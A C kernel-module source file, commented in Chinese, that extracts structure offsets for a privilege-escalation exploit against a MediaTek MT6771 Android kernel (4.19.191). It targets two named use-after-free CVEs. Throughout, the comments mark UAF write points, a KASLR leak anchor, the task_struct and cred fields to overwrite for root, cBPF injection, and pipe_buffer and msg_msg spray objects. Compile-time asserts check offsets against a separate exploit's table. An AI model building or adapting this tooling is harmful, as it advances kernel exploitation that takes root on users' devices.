/*
 * uar_offs.c — UAR (CVE-2026-143204 / CVE-2026-143466) 结构体偏移提取器
 *
 * 目标：MT6771 / 4.19.191 / B 槽（boot_b 实证 .config，已 olddefconfig 归一）
 * 原理：char probe[1 + offsetof(T, m)] —— ELF 符号 st_size == 偏移+1；
 *       make M=. uar_offs.o 编出 .o，readelf -s 读符号 size 即得偏移/sizeof。
 *       纯编译期求值，无需 insmod / modpost。
 *
 * 字段名严格按 4.19 实测定义（位域不取 offsetof，另行标注包含字节）。
 * 编译期断言交叉验证 e 的 74 项偏移表（cred 侧 4 个关键值）。
 */
#include <linux/module.h>
#include <linux/skbuff.h>
#include <linux/filter.h>
#include <linux/cred.h>
#include <linux/sched.h>
#include <linux/fs.h>
#include <linux/pipe_fs_i.h>
#include <linux/msg.h>
#include <linux/tcp.h>
#include <net/sock.h>
#include <net/tcp.h>
#include <net/inet_sock.h>
#include <net/inet_connection_sock.h>
#include <net/request_sock.h>
#include <net/ipv6.h>
#include <linux/ipv6.h>

/* ---------- 技巧：符号大小 = 值 + 1（bitfield 无法 offsetof，标注在产物注释里） ---------- */
#define P(T, m) char P_##T##__##m[1 + offsetof(struct T, m)]
#define S(T)    char S_##T[sizeof(struct T)]

/* ============ 143204 UAF 对象：sk_buff（skbuff_head_cache 专用 slab） ============ */
S(sk_buff);
P(sk_buff, next);
P(sk_buff, prev);
P(sk_buff, rbnode);		/* ★ ofo 红黑树节点 —— 143204 UAF 写点 */
P(sk_buff, list);
P(sk_buff, tstamp);
P(sk_buff, sk);			/* ★ 回指 sock —— 泄露/伪造核心 */
P(sk_buff, dev);
P(sk_buff, cb);			/* ★ TCP_SKB_CB 载体（seq/end_seq 在此） */
P(sk_buff, _skb_refdst);
P(sk_buff, destructor);
#if defined(CONFIG_NF_CONNTRACK) || defined(CONFIG_NF_CONNTRACK_MODULE)
P(sk_buff, _nfct);
#endif
P(sk_buff, len);
P(sk_buff, data_len);
P(sk_buff, mac_len);
P(sk_buff, hdr_len);
P(sk_buff, queue_mapping);
P(sk_buff, __cloned_offset);	/* CLONED_OFFSET() —— cloned/fclone 位域所在字节 */
P(sk_buff, headers_start);
P(sk_buff, inner_protocol);
P(sk_buff, inner_transport_header);
P(sk_buff, inner_network_header);
P(sk_buff, inner_mac_header);
P(sk_buff, protocol);
P(sk_buff, transport_header);
P(sk_buff, network_header);
P(sk_buff, mac_header);
P(sk_buff, headers_end);
P(sk_buff, tail);
P(sk_buff, end);
P(sk_buff, head);		/* 假 skb 数据区控制 */
P(sk_buff, data);
P(sk_buff, truesize);
P(sk_buff, users);		/* 引用计数 */
P(sk_buff, vlan_proto);
P(sk_buff, vlan_tci);
P(sk_buff, mark);

/* skb_shared_info（位于 skb_end_pointer 处） */
S(skb_shared_info);
P(skb_shared_info, nr_frags);
P(skb_shared_info, tx_flags);
P(skb_shared_info, gso_size);
P(skb_shared_info, gso_segs);
P(skb_shared_info, gso_type);
P(skb_shared_info, frag_list);
P(skb_shared_info, hwtstamps);
P(skb_shared_info, tskey);
P(skb_shared_info, dataref);
P(skb_shared_info, destructor_arg);

/* TCP_SKB_CB（143204 里 end_seq 比较依赖它） */
S(tcp_skb_cb);
P(tcp_skb_cb, seq);
P(tcp_skb_cb, end_seq);
P(tcp_skb_cb, tcp_tw_isn);
P(tcp_skb_cb, tcp_flags);
P(tcp_skb_cb, sacked);
P(tcp_skb_cb, ip_dsfield);
P(tcp_skb_cb, ack_seq);
/* 位域（不可 offsetof，容器字节 = headers 内 cb+12 起的 u8）：
 * txstamp_ack:1, eor:1, has_rxtstamp:1, unused:5 */

/* ============ sock（sk_data_ready = sock_def_readable → KASLR 锚点） ============ */
S(sock);
S(sock_common);
P(sock_common, skc_addrpair);
P(sock_common, skc_daddr);
P(sock_common, skc_rcv_saddr);
P(sock_common, skc_hash);
P(sock_common, skc_portpair);
P(sock_common, skc_dport);
P(sock_common, skc_num);
P(sock_common, skc_family);
P(sock_common, skc_state);
P(sock_common, skc_bound_dev_if);
P(sock_common, skc_bind_node);
P(sock_common, skc_prot);	/* ★ proto* → tcp_prot (.data)，泄露用 */
P(sock_common, skc_net);
P(sock_common, skc_v6_daddr);
P(sock_common, skc_v6_rcv_saddr);
P(sock_common, skc_cookie);
P(sock_common, skc_flags);
P(sock_common, skc_listener);
P(sock_common, skc_tw_dr);
P(sock_common, skc_rxhash);
P(sock_common, skc_incoming_cpu);
P(sock_common, skc_rcv_wnd);
P(sock_common, skc_tw_rcv_nxt);
/* 位域（容器字节 = skc_family+2）：skc_reuse:4, skc_reuseport:1,
 * skc_ipv6only:1, skc_net_refcnt:1 */

P(sock, sk_lock);
P(sock, sk_drops);
P(sock, sk_error_queue);
P(sock, sk_receive_queue);
P(sock, sk_backlog);
P(sock, sk_forward_alloc);
P(sock, sk_rxhash);
P(sock, sk_napi_id);
P(sock, sk_ll_usec);
P(sock, sk_rcvbuf);
P(sock, sk_filter);		/* cBPF 挂载点 */
P(sock, sk_wq);
#ifdef CONFIG_XFRM
P(sock, sk_policy);
#endif
P(sock, sk_rx_dst);
P(sock, sk_dst_cache);
P(sock, sk_wmem_alloc);
P(sock, sk_omem_alloc);
P(sock, sk_sndbuf);
P(sock, sk_tsflags);
P(sock, sk_user_data);
P(sock, sk_frag);
P(sock, sk_peek_off);
P(sock, sk_send_head);
#ifdef CONFIG_SECURITY
P(sock, sk_security);		/* SELinux blob */
#endif
P(sock, sk_mark);
#ifdef CONFIG_SOCK_CGROUP_DATA
P(sock, sk_cgrp_data);
#endif
#ifdef CONFIG_MEMCG
P(sock, sk_memcg);
#endif
P(sock, sk_write_pending);
P(sock, sk_dst_pending_confirm);
P(sock, sk_lingertime);
P(sock, sk_sndtimeo);
P(sock, sk_rcvtimeo);
P(sock, sk_err);
P(sock, sk_err_soft);
P(sock, sk_ack_backlog);
P(sock, sk_max_ack_backlog);
P(sock, sk_priority);
P(sock, sk_pacing_rate);
P(sock, sk_max_pacing_rate);
P(sock, sk_tskey);
P(sock, sk_socket);		/* socket* → file → f_cred 链 */
P(sock, sk_reuseport_cb);
P(sock, sk_callback_lock);
P(sock, sk_stamp);
P(sock, sk_uid);
P(sock, sk_data_ready);		/* ★ KASLR 泄露锚点（= sock_def_readable） */
P(sock, sk_write_space);	/* = sock_def_write_space */
P(sock, sk_error_report);
P(sock, sk_backlog_rcv);
P(sock, sk_destruct);		/* = inet_sock_destruct */
P(sock, sk_timer);
/* 位域（456-462 行的 32bit 单元，紧邻 sk_lingertime 之前）：
 * sk_padding:1, sk_kern_sock:1, sk_no_check_tx:1, sk_no_check_rx:1,
 * sk_userlocks:4, sk_protocol:8, sk_type:16 */

/* ============ 143204 核心：tcp_sock ofo 相关 ============ */
S(tcp_sock);
P(tcp_sock, inet_conn);
P(tcp_sock, snd_una);
P(tcp_sock, snd_nxt);
P(tcp_sock, snd_sml);
P(tcp_sock, rcv_tstamp);
P(tcp_sock, lsndtime);
P(tcp_sock, tsoffset);
P(tcp_sock, snd_wl1);
P(tcp_sock, snd_wnd);
P(tcp_sock, max_window);
P(tcp_sock, mss_cache);
P(tcp_sock, window_clamp);
P(tcp_sock, rcv_wnd);
P(tcp_sock, write_seq);
P(tcp_sock, copied_seq);
P(tcp_sock, rcv_nxt);
P(tcp_sock, rcv_wup);
P(tcp_sock, segs_out);
P(tcp_sock, segs_in);
P(tcp_sock, data_segs_in);
P(tcp_sock, data_segs_out);
P(tcp_sock, bytes_acked);
P(tcp_sock, bytes_received);
P(tcp_sock, snd_ssthresh);
P(tcp_sock, snd_cwnd);
P(tcp_sock, snd_cwnd_cnt);
P(tcp_sock, snd_cwnd_clamp);
P(tcp_sock, snd_cwnd_used);
P(tcp_sock, snd_cwnd_stamp);
P(tcp_sock, total_retrans);
P(tcp_sock, retrans_stamp);
P(tcp_sock, undo_marker);
P(tcp_sock, undo_retrans);
P(tcp_sock, urg_seq);
P(tcp_sock, urg_data);
P(tcp_sock, rx_opt);
P(tcp_sock, mtu_info);
P(tcp_sock, retransmit_skb_hint);	/* ★ 相邻提示指针 */
P(tcp_sock, lost_skb_hint);
P(tcp_sock, highest_sack);		/* ★ 指向 ofo/retransmit 树的 skb */
P(tcp_sock, lost_cnt_hint);
P(tcp_sock, out_of_order_queue);	/* ★ 143204 核心：ofo 红黑树根 */
P(tcp_sock, ooo_last_skb);		/* ★ 143204 核心：UAF 写点 */
P(tcp_sock, rcv_rtt_est);
P(tcp_sock, rcvq_space);
P(tcp_sock, fastopen_rsk);

/* inet_connection_sock */
S(inet_connection_sock);
P(inet_connection_sock, icsk_accept_queue);
P(inet_connection_sock, icsk_bind_hash);
P(inet_connection_sock, icsk_timeout);
P(inet_connection_sock, icsk_retransmit_timer);
P(inet_connection_sock, icsk_delack_timer);
P(inet_connection_sock, icsk_af_ops);
P(inet_connection_sock, icsk_ca_ops);
P(inet_connection_sock, icsk_retransmits);
P(inet_connection_sock, icsk_pending);
P(inet_connection_sock, icsk_backoff);
P(inet_connection_sock, icsk_probes_out);
P(inet_connection_sock, icsk_rto);
P(inet_connection_sock, icsk_pmtu_cookie);
P(inet_connection_sock, icsk_ext_hdr_len);
P(inet_connection_sock, icsk_ack);
P(inet_connection_sock, icsk_mtup);
P(inet_connection_sock, icsk_user_timeout);

/* request_sock / queue / inet&tcp 扩展（listen+shutdown+connect 角色转换路径） */
S(request_sock);
P(request_sock, __req_common);
P(request_sock, dl_next);
P(request_sock, mss);
P(request_sock, num_retrans);
P(request_sock, ts_recent);
P(request_sock, rsk_timer);
P(request_sock, rsk_ops);
P(request_sock, sk);		/* ★ 子 socket 指针（丢弃点） */
P(request_sock, saved_syn);
P(request_sock, secid);
P(request_sock, peer_secid);
/* 位域：cookie_ts:1, num_timeout:7（紧跟 num_retrans） */

S(request_sock_queue);
P(request_sock_queue, rskq_lock);
P(request_sock_queue, rskq_defer_accept);
P(request_sock_queue, synflood_warned);
P(request_sock_queue, qlen);
P(request_sock_queue, young);
P(request_sock_queue, rskq_accept_head);
P(request_sock_queue, rskq_accept_tail);
P(request_sock_queue, fastopenq);

S(inet_request_sock);
P(inet_request_sock, req);
P(inet_request_sock, ir_mark);
P(inet_request_sock, ireq_opt);
P(inet_request_sock, ipv6_opt);
P(inet_request_sock, pktopts);
/* 位域（req 之后的 u16）：snd_wscale:4, rcv_wscale:4, tstamp_ok:1,
 * sack_ok:1, wscale_ok:1, ecn_ok:1, acked:1, no_srccheck:1, smc_ok:1 */

S(tcp_request_sock);
P(tcp_request_sock, req);
P(tcp_request_sock, af_specific);
P(tcp_request_sock, snt_synack);
P(tcp_request_sock, tfo_listener);
P(tcp_request_sock, txhash);
P(tcp_request_sock, rcv_isn);
P(tcp_request_sock, snt_isn);
P(tcp_request_sock, ts_off);
P(tcp_request_sock, last_oow_ack_time);
P(tcp_request_sock, rcv_nxt);

/* ============ 143466 核心：inet_sock.pinet6 / ipv6_pinfo / tcp6_sock ============ */
S(inet_sock);
P(inet_sock, sk);		/* == 0（首成员） */
P(inet_sock, pinet6);		/* ★ 143466 命门 */
P(inet_sock, inet_saddr);
P(inet_sock, uc_ttl);
P(inet_sock, cmsg_flags);
P(inet_sock, inet_sport);
P(inet_sock, inet_id);
P(inet_sock, inet_opt);
P(inet_sock, rx_dst_ifindex);
P(inet_sock, tos);
P(inet_sock, min_ttl);
P(inet_sock, mc_ttl);
P(inet_sock, pmtudisc);
P(inet_sock, rcv_tos);
P(inet_sock, convert_csum);
P(inet_sock, uc_index);
P(inet_sock, mc_index);
P(inet_sock, mc_addr);
P(inet_sock, mc_list);
P(inet_sock, cork);
/* 位域（pmtudisc 后两字节）：recverr:1, is_icsk:1, freebind:1, hdrincl:1,
 * mc_loop:1, transparent:1, mc_all:1, nodefrag:1, bind_address_no_port:1,
 * defer_connect:1 */

S(ipv6_pinfo);
P(ipv6_pinfo, saddr);
P(ipv6_pinfo, sticky_pktinfo);
P(ipv6_pinfo, daddr_cache);
P(ipv6_pinfo, saddr_cache);
P(ipv6_pinfo, flow_label);
P(ipv6_pinfo, frag_size);
P(ipv6_pinfo, ucast_oif);
P(ipv6_pinfo, mcast_oif);
P(ipv6_pinfo, rxopt);
P(ipv6_pinfo, min_hopcount);
P(ipv6_pinfo, tclass);
P(ipv6_pinfo, rcv_flowinfo);
P(ipv6_pinfo, dst_cookie);
P(ipv6_pinfo, rx_dst_cookie);
P(ipv6_pinfo, ipv6_mc_list);	/* ★ 143466 清理路径读写点 */
P(ipv6_pinfo, ipv6_ac_list);
P(ipv6_pinfo, ipv6_fl_list);	/* ★ 143466 清理路径读写点 */
P(ipv6_pinfo, opt);		/* ipv6_txoptions* */
P(ipv6_pinfo, pktoptions);	/* ★ 143466：残留 skb 指针 */
P(ipv6_pinfo, rxpmtu);		/* ★ 143466：残留 skb 指针 */
P(ipv6_pinfo, cork);
/* 位域：hop_limit:9（frag_size 后 2 字节单元）；mcast_hops:9 + mc_loop:1；
 * recverr..autoflowlabel_set 的 u16 块 */

/* tcp6_sock —— IPv6 TCP socket 实际分配对象（tcp_sock + ipv6_pinfo 尾随） */
S(tcp6_sock);
P(tcp6_sock, tcp);
P(tcp6_sock, inet6);		/* ★ 143466：np = &tcp6->inet6，UAF 对象起点 */

/* ============ 落地：cred（交叉验证 e 的 74 项表） ============ */
S(cred);
P(cred, usage);
P(cred, uid);
P(cred, gid);
P(cred, suid);
P(cred, sgid);
P(cred, euid);
P(cred, egid);
P(cred, fsuid);
P(cred, fsgid);
P(cred, securebits);
P(cred, cap_inheritable);
P(cred, cap_permitted);
P(cred, cap_effective);
P(cred, cap_bset);
P(cred, cap_ambient);
#ifdef CONFIG_KEYS
P(cred, jit_keyring);
P(cred, session_keyring);
P(cred, process_keyring);
P(cred, thread_keyring);
P(cred, request_key_auth);
#endif
#ifdef CONFIG_SECURITY
P(cred, security);
#endif
P(cred, user);
P(cred, user_ns);
P(cred, group_info);

/* task_struct 的 cred 指针（任意读改 cred 用） */
P(task_struct, real_cred);
P(task_struct, cred);
P(task_struct, comm);
P(task_struct, pid);
P(task_struct, tgid);
P(task_struct, tasks);

/* ============ 原语辅助对象 ============ */
S(pipe_buffer);
P(pipe_buffer, page);
P(pipe_buffer, offset);
P(pipe_buffer, len);
P(pipe_buffer, ops);
P(pipe_buffer, flags);
P(pipe_buffer, private);
S(pipe_inode_info);
P(pipe_inode_info, mutex);
P(pipe_inode_info, wait);
P(pipe_inode_info, nrbufs);
P(pipe_inode_info, curbuf);
P(pipe_inode_info, buffers);
P(pipe_inode_info, readers);
P(pipe_inode_info, writers);
P(pipe_inode_info, files);
P(pipe_inode_info, waiting_writers);
P(pipe_inode_info, r_counter);
P(pipe_inode_info, w_counter);
P(pipe_inode_info, bufs);

S(msg_msg);
P(msg_msg, m_list);
P(msg_msg, m_type);
P(msg_msg, m_ts);
P(msg_msg, next);
P(msg_msg, security);

S(sk_filter);
P(sk_filter, refcnt);
P(sk_filter, prog);
S(bpf_prog);
P(bpf_prog, pages);
P(bpf_prog, len);
P(bpf_prog, jited_len);
P(bpf_prog, aux);
P(bpf_prog, bpf_func);
P(bpf_prog, insnsi);

/* socket → file → f_cred 提权链 */
S(socket);
P(socket, state);
P(socket, type);
P(socket, flags);
P(socket, file);
P(socket, sk);
P(socket, ops);
S(socket_alloc);
P(socket_alloc, socket);
P(socket_alloc, vfs_inode);
S(file);
P(file, f_path);
P(file, f_inode);
P(file, f_op);
P(file, f_count);
P(file, f_flags);
P(file, f_mode);
P(file, f_pos);
P(file, f_cred);		/* ★ 提权链终点 */
P(file, f_version);
#ifdef CONFIG_SECURITY
P(file, f_security);
#endif
P(file, private_data);

/* sock_fprog（cBPF 注入） */
S(sock_fprog);
P(sock_fprog, len);
P(sock_fprog, filter);

/* ============ 编译期断言：交叉验证 e 的 74 项表（cred 侧） ============ */
/* e: target_419.h CRED_UID_OFF=0x4 / CRED_SECUREBITS_OFF=0x24
 *    CRED_CAPS_OFF=0x28 / CRED_SECURITY_OFF=0x78                      */
#define ASSERT_EQ(name, a, b) typedef char assert_##name[((long)(a) == (long)(b)) ? 1 : -1]
ASSERT_EQ(cred_uid_vs_e,       offsetof(struct cred, uid),             0x4);
ASSERT_EQ(cred_secbits_vs_e,   offsetof(struct cred, securebits),      0x24);
ASSERT_EQ(cred_caps_vs_e,      offsetof(struct cred, cap_inheritable), 0x28);
ASSERT_EQ(cred_security_vs_e,  offsetof(struct cred, security),        0x78);

/* ============ 宽度探针（sk_buff_data_t 在 64 位上是 u32 偏移或指针） ============ */
char SZ_sk_buff_data_t[sizeof(sk_buff_data_t)];

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("UAR offset extractor for 4.19.191 B-slot (MT6771)");
